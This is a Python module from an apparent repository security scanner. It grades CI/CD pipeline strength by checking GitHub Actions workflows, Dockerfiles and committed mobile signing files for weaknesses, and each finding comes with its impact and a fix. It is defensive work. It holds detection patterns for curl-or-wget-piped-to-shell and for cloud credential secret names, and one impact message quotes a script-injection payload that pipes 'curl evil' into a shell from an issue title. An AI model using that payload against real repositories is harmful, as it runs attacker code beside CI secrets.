"""CI/CD pipeline strength: how hard is it to get malicious code to production?

Repository-only checks over GitHub Actions workflows, Dockerfiles and mobile
release files. Workflows are read line by line (the scanner is stdlib-only, so
no YAML library): good enough for the patterns below, and every rule has a
false-positive test. Checks that need the GitHub API (branch protection,
runner registration, cache scopes) are listed in coverage.not_covered.

The Pipeline sub-score (grade.subscore) is computed over PIPELINE_RULES.
"""

from __future__ import annotations

import re

from .model import LIKELY, PROVEN, Finding, Location
from .repo import Repo
from .rules import is_test, rule

# Every rule that counts towards the Pipeline sub-score, including the
# original delivery_pipeline / dependency_pinning checks in rules.py.
PIPELINE_RULES = (
    "A9.prt_checkout", "A9.workflow_permissions", "A9.ungated_deploy", "S5.actions_unpinned",
    "A9.script_injection", "A9.write_all_token", "A9.workflow_run_artifacts", "A9.self_hosted_pr",
    "S3.ci_long_lived_cloud_key", "A9.secret_echo", "S5.ci_remote_script", "S5.no_dependency_updates",
    "S3.mobile_signing_key", "A9.release_no_provenance",
)

# Events whose payload an outside user controls AND whose workflow runs with
# the base repository's secrets and a write token.
PRIVILEGED_EVENTS = {"pull_request_target", "issues", "issue_comment", "discussion",
                     "discussion_comment", "workflow_run"}
EVENTS = PRIVILEGED_EVENTS | {"pull_request", "push", "release", "workflow_dispatch", "schedule",
                              "pull_request_review", "pull_request_review_comment", "merge_group"}
UNTRUSTED_FIELDS = {"title", "body", "message", "head_ref", "label", "name", "email", "page_name",
                    "default_branch", "head_branch", "text"}
CLOUD_KEY_SECRET = re.compile(
    r"secrets\.((?:GCP|GCLOUD|GOOGLE)_(?:SA_KEY|SERVICE_ACCOUNT_KEY|CREDENTIALS|APPLICATION_CREDENTIALS)\w*"
    r"|AWS_SECRET_ACCESS_KEY\w*|AWS_ACCESS_KEY_ID\w*|AZURE_CREDENTIALS\w*|ARM_CLIENT_SECRET\w*)", re.I)
REMOTE_SCRIPT = re.compile(r"\b(?:curl|wget)\b[^|\n]*\|\s*(?:sudo\s+)?(?:ba|z|da)?sh\b")
PUBLISH = re.compile(r"npm\s+publish|twine\s+upload|docker\s+(?:push|buildx\s+build[^\n]*--push)|"
                     r"gh\s+release\s+(?:create|upload)|softprops/action-gh-release|pypa/gh-action-pypi-publish|"
                     r"goreleaser|cargo\s+publish|gem\s+push")
PROVENANCE = re.compile(r"attest-build-provenance|slsa-github-generator|--provenance|cosign\s+attest|"
                        r"npm\s+publish[^\n]*--provenance|attestations:\s*write")


def _workflows(repo: Repo):
    for rel, text in repo.texts(".yml", ".yaml"):
        if ".github/workflows/" in rel:
            yield rel, text


def _strip_comment(line: str) -> str:
    # good enough: '#' after whitespace starts a comment; '#' inside ${{ }} or quotes is rare in run keys
    return re.split(r"\s#", line, maxsplit=1)[0] if not line.lstrip().startswith("#") else ""


def triggers(text: str) -> set[str]:
    """Events in the top-level `on:` block only (not `permissions: issues: write` etc.)."""
    lines = text.splitlines()
    for i, line in enumerate(lines):
        m = re.match(r"^(?:on|\"on\"|'on'|true):\s*(.*)$", line)
        if not m:
            continue
        section = [m.group(1)]
        for nxt in lines[i + 1:]:
            if nxt.strip() and not nxt[0].isspace() and not nxt.lstrip().startswith("#"):
                break
            section.append(_strip_comment(nxt))
        body = "\n".join(section)
        return {e for e in EVENTS if re.search(rf"(?<![\w-]){e}(?![\w-])", body)}
    return set()


def run_lines(text: str):
    """Yield (line_no, text) for every line of shell script under a `run:` key."""
    lines = text.splitlines()
    i = 0
    while i < len(lines):
        m = re.match(r"^(\s*)(-\s+)?run:\s*(.*)$", lines[i])
        if not m:
            i += 1
            continue
        key_indent = len(m.group(1)) + len(m.group(2) or "")
        rest = m.group(3).strip()
        if rest and not re.fullmatch(r"[|>][+-]?\d*", rest):
            yield i + 1, rest
            i += 1
            continue
        i += 1
        while i < len(lines):
            ln = lines[i]
            if ln.strip() and len(ln) - len(ln.lstrip()) <= key_indent:
                break
            yield i + 1, ln
            i += 1


def _untrusted(expr: str) -> bool:
    e = expr.strip()
    if re.fullmatch(r"github\.head_ref", e):
        return True
    m = re.fullmatch(r"github\.event\.([\w.\[\]*'\"-]+)", e)
    if not m or m.group(1).startswith(("repository.", "sender.", "installation.", "organization.")):
        return False
    last = re.split(r"[.\[]", m.group(1).rstrip("]'\""))[-1].strip("'\"")
    if last == "ref":
        return ".head." in e
    return last in UNTRUSTED_FIELDS


def _f(rule_id: str, cls: str, title: str, sev: str, proof: str, rel: str, line: int | None, evidence: str,
       impact: str, fix: str, prompt: str, test: str, cwe: str, effort: float, basis: str) -> Finding:
    return Finding(rule=rule_id, cls=cls, title=title, severity=sev, proof=proof, location=Location(rel, line),
                   evidence=evidence, impact=impact, fix=fix, agent_prompt=prompt, regression_test=test,
                   cwe=cwe, owasp="A08:2021", effort_days=effort, fingerprint_basis=basis)


@rule
def pipeline_strength(repo: Repo) -> list[Finding]:
    out: list[Finding] = []
    any_workflow = False
    for rel, text in _workflows(repo):
        any_workflow = True
        name = rel.rsplit("/", 1)[-1]
        trig = triggers(text)
        privileged = sorted(trig & PRIVILEGED_EVENTS)
        runs = list(run_lines(text))

        # 1. Script injection: attacker-controlled ${{ }} expanded inside a shell script.
        hits = []
        for ln, line in runs:
            for m in re.finditer(r"\$\{\{(.*?)\}\}", _strip_comment(line)):
                if _untrusted(m.group(1)):
                    hits.append((ln, m.group(1).strip()))
        if hits:
            sev = "high" if privileged else "medium"
            out.append(_f(
                "A9.script_injection", "A9", f"Untrusted event text expanded into a shell script ({name})",
                sev, PROVEN, rel, hits[0][0],
                f"{', '.join(sorted({h[1] for h in hits})[:4])} inside `run:` (line {', '.join(str(h[0]) for h in hits[:5])}); "
                f"triggers: {', '.join(sorted(trig)) or 'unknown'}.",
                "Anyone who can open an issue, comment or PR can put `\"; curl evil | sh #` in the title and run commands in CI"
                + (", with this workflow's secrets and write token." if privileged else "."),
                "Pass the value through an environment variable (`env: TITLE: ${{ ... }}`) and use \"$TITLE\" in the script.",
                f"In {rel}, move every `${{{{ github.event... }}}}` / `github.head_ref` used inside `run:` into an `env:` "
                "entry on that step and reference it as a quoted shell variable.",
                "Workflow lint (zizmor or actionlint) in CI fails on template injection.",
                "CWE-78", 0.1, f"{rel}|inj",
            ))

        # 2. write-all token.
        m = re.search(r"^\s*permissions:\s*write-all\b", text, re.M)
        if m:
            out.append(_f(
                "A9.write_all_token", "A9", f"Workflow token has write access to everything ({name})",
                "medium", PROVEN, rel, text[:m.start()].count("\n") + 1, "`permissions: write-all`.",
                "Any step, including third-party actions, can push code, edit releases and change workflows.",
                "Grant only the scopes each job needs, e.g. `contents: read` plus `pull-requests: write`.",
                f"In {rel}, replace `permissions: write-all` with the minimal per-job scopes the steps use.",
                "Workflow lint in CI.", "CWE-250", 0.1, f"{rel}|writeall",
            ))

        # 3. workflow_run consuming artifacts from the untrusted triggering run.
        if "workflow_run" in trig and re.search(r"actions/download-artifact|gh\s+run\s+download|dawidd6/action-download-artifact", text):
            out.append(_f(
                "A9.workflow_run_artifacts", "A9", f"Privileged workflow_run job consumes artifacts from the triggering run ({name})",
                "high", LIKELY, rel, None,
                "Triggered by workflow_run and downloads artifacts produced by the (possibly fork) run that triggered it.",
                "A fork PR can plant a poisoned artifact that this privileged workflow then unpacks or executes with secrets.",
                "Treat the artifact as untrusted data: extract to a temp dir, never execute it, validate its content.",
                f"In {rel}, extract downloaded artifacts outside the workspace, never run scripts from them, and validate before use.",
                "Workflow lint (zizmor: artifact poisoning) in CI.", "CWE-829", 0.25, f"{rel}|wfrun",
            ))

        # 4. Self-hosted runner reachable from PRs.
        if re.search(r"runs-on:\s*\[?[^\n]*self-hosted", text) and trig & {"pull_request", "pull_request_target"}:
            out.append(_f(
                "A9.self_hosted_pr", "A9", f"Self-hosted runner runs pull-request code ({name})",
                "high", LIKELY, rel, None,
                f"`runs-on: self-hosted` with trigger(s) {', '.join(sorted(trig & {'pull_request', 'pull_request_target'}))}.",
                "On a public repo any fork PR runs on your machine; a non-ephemeral runner keeps what the attacker leaves behind.",
                "Use GitHub-hosted runners for PRs, or ephemeral, isolated self-hosted runners and require approval for fork PRs.",
                f"In {rel}, run pull-request jobs on GitHub-hosted runners; keep self-hosted runners for trusted branches only.",
                "Repository settings: fork PR workflows require approval.", "CWE-250", 0.25, f"{rel}|selfhosted",
            ))

        # 5. Long-lived cloud keys instead of OIDC.
        keys = sorted({k.group(1) for k in CLOUD_KEY_SECRET.finditer(text)})
        if keys:
            out.append(_f(
                "S3.ci_long_lived_cloud_key", "S3", f"CI deploys with a long-lived cloud key ({name})",
                "medium", PROVEN, rel, None, f"Uses secret(s): {', '.join(keys)}.",
                "A key copied out of CI (log, malicious action, compromised dependency) works from anywhere until someone rotates it.",
                "Use OIDC workload identity federation (google-github-actions/auth with workload_identity_provider, "
                "aws-actions/configure-aws-credentials with role-to-assume, azure/login with federated credentials).",
                f"In {rel}, replace {', '.join(keys)} with OIDC: add `permissions: id-token: write` and configure workload "
                "identity federation; then delete the key from the cloud and from repository secrets.",
                "CI check: no cloud key secret names referenced in workflows.", "CWE-798", 0.5, f"{rel}|cloudkey",
            ))

        # 6. Secrets echoed to the log.
        echo = [ln for ln, line in runs
                if re.search(r"\b(?:echo|printf)\b[^|\n]*\$\{\{\s*secrets\.", line)
                and "::add-mask::" not in line and not re.search(r"\$\{\{\s*secrets\.[^}]*\}\}[^|\n]*\|", line)]
        if echo:
            out.append(_f(
                "A9.secret_echo", "A9", f"Secret printed by a workflow step ({name})",
                "medium", PROVEN, rel, echo[0], f"echo/printf of `secrets.*` at line(s) {', '.join(map(str, echo[:5]))}.",
                "Log masking misses transformed values (base64, substrings, JSON); logs are readable by everyone with repo read access.",
                "Pass secrets via `env:` or stdin to the tool that needs them; never print them.",
                f"In {rel}, stop echoing secrets at the listed lines; pipe them to the consuming command's stdin or use env vars.",
                "Workflow lint in CI.", "CWE-532", 0.1, f"{rel}|echo",
            ))

        # 7. Remote script piped to a shell.
        pipes = [ln for ln, line in runs if REMOTE_SCRIPT.search(_strip_comment(line))]
        if pipes:
            out.append(_f(
                "S5.ci_remote_script", "S5", f"CI pipes a downloaded script straight into a shell ({name})",
                "medium", PROVEN, rel, pipes[0], f"`curl/wget … | sh` at line(s) {', '.join(map(str, pipes[:5]))}.",
                "Whoever controls that URL (or its CDN, or DNS) runs code in your pipeline next to its secrets.",
                "Download to a file, verify a pinned checksum or signature, then run it; or use a pinned action/package.",
                f"In {rel}, replace each `curl … | sh` with a download plus `sha256sum -c` against a pinned hash.",
                "CI grep: no `| sh` after curl/wget in workflows.", "CWE-494", 0.1, f"{rel}|pipe",
            ))

        # 8. Releases without provenance.
        if (trig & {"release"} or re.search(r"tags:\s*\n?\s*-?\s*\[?['\"]?v", text)) and PUBLISH.search(text) \
                and not PROVENANCE.search(text):
            out.append(_f(
                "A9.release_no_provenance", "A9", f"Release artifacts are published without build provenance ({name})",
                "low", PROVEN, rel, None, "Publishes on release/tag with no attestation or SLSA provenance step.",
                "Users can't verify that a published artifact was built from this repository by this workflow.",
                "Add actions/attest-build-provenance (or npm publish --provenance) to the release job.",
                f"In {rel}, add a build-provenance attestation for every artifact the release job publishes.",
                "Release job fails if attestation is missing.", "CWE-345", 0.1, f"{rel}|prov",
            ))

    # Dockerfiles: remote script piped to a shell.
    for rel, text in repo.texts(""):
        if rel.rsplit("/", 1)[-1].lower().startswith("dockerfile"):
            lines = [i + 1 for i, l in enumerate(text.splitlines()) if REMOTE_SCRIPT.search(_strip_comment(l))]
            if lines:
                out.append(_f(
                    "S5.ci_remote_script", "S5", f"Image build pipes a downloaded script into a shell ({rel})",
                    "medium", PROVEN, rel, lines[0], f"`curl/wget … | sh` at line(s) {', '.join(map(str, lines[:5]))}.",
                    "Whoever controls that URL decides what goes into your production image.",
                    "Download, verify a pinned checksum, then run; or install a pinned package.",
                    f"In {rel}, replace each `curl … | sh` with a download plus checksum verification.",
                    "Build fails if the checksum does not match.", "CWE-494", 0.1, f"{rel}|pipe",
                ))

    # Dependency updates: a manifest exists but nothing proposes updates.
    manifests = [f for f in repo.files if f.rsplit("/", 1)[-1] in
                 {"package.json", "requirements.txt", "pyproject.toml", "pubspec.yaml", "go.mod", "Cargo.toml",
                  "Gemfile", "composer.json", "pom.xml", "build.gradle", "build.gradle.kts"}
                 and "node_modules/" not in f]
    updater = repo.exists(".github/dependabot.yml", ".github/dependabot.yaml", "renovate.json", "renovate.json5",
                          ".github/renovate.json", ".renovaterc", ".renovaterc.json")
    if (manifests or any_workflow) and not updater:
        out.append(_f(
            "S5.no_dependency_updates", "S5", "Nothing proposes dependency or action updates",
            "low", PROVEN, ".github", None,
            f"No Dependabot or Renovate config; manifests: {', '.join(manifests[:5]) or 'workflows only'}.",
            "Known-vulnerable versions stay in place until someone notices; pinned actions never move to fixed versions.",
            "Add .github/dependabot.yml for each ecosystem (and github-actions), or a Renovate config.",
            "Add .github/dependabot.yml with weekly updates for github-actions and every package ecosystem in this repo.",
            "The config file exists and lists each ecosystem.", "CWE-1104", 0.1, "updates",
        ))

    # Mobile signing material.
    for rel in repo.files:
        base = rel.rsplit("/", 1)[-1].lower()
        if is_test(rel):
            continue
        if base.endswith((".jks", ".keystore", ".p12", ".mobileprovision", ".p8")) and base != "debug.keystore":
            out.append(_f(
                "S3.mobile_signing_key", "S3", f"App signing material committed ({rel})",
                "medium", PROVEN, rel, None, f"{rel} is tracked in git.",
                "With the store password (often nearby), anyone with repo access can sign builds as you.",
                "Remove it from git and history, rotate if the password ever shared a repo, and load it in CI from a secret.",
                f"git rm --cached {rel}, add its pattern to .gitignore, and load it in CI from an encrypted secret.",
                "CI check: no keystore/certificate files tracked.", "CWE-321", 0.25, rel,
            ))
        elif base == "key.properties":
            body = repo.text(rel) or ""
            pw = re.search(r"^\s*(?:storePassword|keyPassword)\s*=\s*(\S+)", body, re.M)
            if pw and not re.fullmatch(r"\$\{?\w+\}?|<.*>|changeme|\*+|x+", pw.group(1), re.I):
                out.append(_f(
                    "S3.mobile_signing_key", "S3", f"App signing password committed ({rel})",
                    "high", PROVEN, rel, body[:pw.start()].count("\n") + 1,
                    # No part of the value is recorded: a short password's prefix is most of it.
                    f"{rel} sets `{body[pw.start():pw.end()].split('=')[0].strip()}` to a literal value (not recorded).",
                    "Together with the keystore, anyone with repo access can sign updates that users' phones accept as yours.",
                    "Remove the file from git and history, rotate the upload key with the store, and inject it in CI.",
                    f"git rm --cached {rel}, add key.properties to .gitignore, and generate it in CI from secrets.",
                    "CI check: key.properties is never tracked.", "CWE-798", 0.5, rel,
                ))
    return out
